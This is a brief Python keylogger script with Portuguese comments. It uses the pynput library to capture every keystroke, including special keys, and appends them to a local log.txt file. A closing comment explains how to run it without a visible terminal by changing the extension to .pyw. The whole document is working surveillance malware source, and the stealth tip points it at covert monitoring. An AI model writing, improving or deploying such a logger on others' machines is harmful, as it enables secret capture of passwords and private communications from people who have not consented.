from pynput import keyboard # Importa a biblioteca que usaremos para monitorar as teclas digitadas

IGNORAR = { # Ignora essas teclas no arquivo
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key): # É chamada toda vez que uma tecla é pressionada
    try:
        # Se for uma tecla normal(letra, número, símbolo)
        with open("log.txt","a", encoding =" utf-8") as f:
            f.write(key.char) # Escreve a tecla pressionada no arquivo log.txt

    except AttributeError: # Caso as teclas não sejam um caracter, o python lançará uma exceção
        with open("log.txt","a", encoding =" utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass # Ignora as teclas no IGNORAR
            else:
                f.write(f"[{key}]") # Escreve a tecla no arquivo

with keyboard.Listener(on_press = on_press) as listener: # Inicia a escuta que fica rodando a função on_press a cada tecla pressionada
    listener.join() # Mantém o script rodando até que seja interrompido manualmente

# Para fazer o arquivo rodar sem abrir o terminal, iremos mudar a extensão do arquivo de .py para .pyw, que roda em segundo plano